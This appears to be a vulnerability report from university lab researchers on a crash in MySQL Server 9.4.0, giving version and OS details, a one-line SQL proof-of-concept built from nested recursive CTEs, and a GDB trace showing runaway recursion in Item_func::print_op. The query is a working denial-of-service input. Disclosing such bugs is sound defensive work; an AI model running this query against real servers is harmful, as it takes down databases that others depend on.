Hi, I found a potential security bug recently in the latest release version of MySQL server which crashes the server. The detail is as follow.

Description:

MySQL server 9.4.0 crashes at Item_func::print_op

Server Version:
MySQL Server 9.4.0 (docker)
docker.io/library/mysql:9.4.0
sha256:90a3b642725710b3a8093cd1bdd678f7c618aa38ea33afd4d5e5fca21c0b88b0

Reported by:
Jingzhou Fu in WingTecher Lab of Tsinghua University
Zhiyong Wu in WingTecher Lab of Tsinghua University
Jie Liang in WingTecher Lab of Tsinghua University and Beihang University (email: liangjie.mailbox.cn@gmail.com)
Qifan Liu in WingTecher Lab of Tsinghua University and Beihang University (email: imchifan@buaa.edu.cn)

OS version and name:
Ubuntu 20.04.2 LTS (Focal Fossa)
Linux 5.4.195-1-pve #1 SMP PVE 5.4.195-1 (Wed, 13 Jul 2022 13:19:46 +0200) x86_64 x86_64 x86_64 GNU/Linux

PoC:
SELECT (WITH RECURSIVE x(x) AS (SELECT 1 UNION SELECT (WITH x AS (WITH x AS (SELECT x) SELECT AVG(10) OVER () IN (SELECT AVG('0') ^ x) FROM x) SELECT x FROM x) + x FROM x) SELECT 1 FROM x);

GDB Trace:
```
#0  0x0000000000eafaf6 in Item_func::print_op(THD const*, String*, enum_query_type) const ()
#1  0x0000000000eafbbc in Item_func::print_op(THD const*, String*, enum_query_type) const ()
#2  0x0000000000eafbbc in Item_func::print_op(THD const*, String*, enum_query_type) const ()
#3  0x0000000000eafbbc in Item_func::print_op(THD const*, String*, enum_query_type) const ()
#4  0x0000000000eafbbc in Item_func::print_op(THD const*, String*, enum_query_type) const ()
#5  0x0000000000eafbbc in Item_func::print_op(THD const*, String*, enum_query_typ   e) const ()
...
#12933 0x0000000000eafbbc in Item_func::print_op(THD const*, String*, enum_query_type) const ()
#12934 0x0000000000eafbbc in Item_func::print_op(THD const*, String*, enum_query_type) const ()
#12935 0x0000000000b6c520 in Query_block::print_item_list(THD const*, String*, enum_query_type) ()
#12936 0x0000000000b81247 in Query_block::print_query_block(THD const*, String*, enum_query_type) ()
#12937 0x0000000000f111ad in Item_subselect::print(THD const*, String*, enum_query_type) const ()
#12938 0x0000000000f113e0 in Item_in_subselect::print(THD const*, String*, enum_query_type) const ()
#12939 0x0000000000eaf98a in Item_func::print_args(THD const*, String*, unsigned int, enum_query_type) const ()
#12940 0x0000000000e5d044 in Item_in_optimizer::print(THD const*, String*, enum_query_type) const ()
#12941 0x0000000000e49ef4 in Item::print_item_w_name(THD const*, String*, enum_query_type) const ()
#12942 0x0000000000b6c5c2 in Query_block::print_item_list(THD const*, String*, enum_query_type) ()
#12943 0x0000000000b81247 in Query_block::print_query_block(THD const*, String*, enum_query_type) ()
#12944 0x0000000001004155 in PT_common_table_expr::print(THD const*, String*, enum_query_type) ()
#12945 0x00000000010042d7 in PT_with_clause::print(THD const*, String*, enum_query_type) ()
#12946 0x0000000000b81dac in Query_expression::print(THD const*, String*, enum_query_type) ()
#12947 0x0000000000f111ad in Item_subselect::print(THD const*, String*, enum_query_type) const ()
#12948 0x0000000000eafbbc in Item_func::print_op(THD const*, String*, enum_query_type) const ()
#12949 0x0000000000e51678 in Item_result_field::raise_numeric_overflow(char const*) ()
#12950 0x0000000000eac648 in Item_func_plus::int_op() ()
#12951 0x0000000000e60f84 in Item::save_in_field_inner(Field*, bool) ()
#12952 0x0000000000b361a5 in copy_funcs(Temp_table_param*, THD const*, Copy_func_type) ()
#12953 0x00000000010fc82b in (anonymous namespace)::MaterializeIterator<(anonymous namespace)::DummyIteratorProfiler>::MaterializeOperand(materialize_iterator::Operand const&, unsigned long long*) ()
#12954 0x00000000010fd85e in (anonymous namespace)::MaterializeIterator<(anonymous namespace)::DummyIteratorProfiler>::Init() ()
#12955 0x0000000000c63f87 in Query_expression::ExecuteIteratorQuery(THD*) ()
#12956 0x0000000000c643aa in Query_expression::execute(THD*) ()
#12957 0x0000000000bf5f53 in Sql_cmd_dml::execute_inner(THD*) ()
#12958 0x0000000000bf475f in Sql_cmd_dml::execute(THD*) ()
#12959 0x0000000000baf70a in mysql_execute_command(THD*, bool) ()
#12960 0x0000000000bb32ef in dispatch_sql_command(THD*, Parser_state*, bool) ()
#12961 0x0000000000bb541a in dispatch_command(THD*, COM_DATA const*, enum_server_command) ()
#12962 0x0000000000bb61c9 in do_command(THD*) ()
#12963 0x0000000000ced6ef in handle_connection ()
#12964 0x0000000001df4532 in pfs_spawn_thread ()
#12965 0x00007f2f3ca121aa in start_thread () from target:/lib64/libc.so.6
#12966 0x00007f2f3ca965b4 in clone () from target:/lib64/libc.so.6
```
